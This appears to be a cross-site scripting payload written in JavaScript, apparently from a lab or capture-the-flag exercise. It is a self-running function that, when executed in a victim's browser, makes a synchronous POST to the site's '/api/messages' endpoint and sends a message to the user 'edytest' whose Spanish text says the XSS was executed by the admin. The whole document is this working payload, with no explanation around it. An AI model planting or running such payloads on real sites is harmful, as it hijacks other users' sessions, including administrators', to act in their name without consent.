(() => {
  const xhr = new XMLHttpRequest();

  xhr.open("POST", "/api/messages", false);
  xhr.setRequestHeader("Content-Type", "application/json");

  xhr.send(JSON.stringify({
    to: "edytest",
    message: "XSS_SINCRONO_EJECUTADO_POR_ADMIN",
    url: ""
  }));
})();
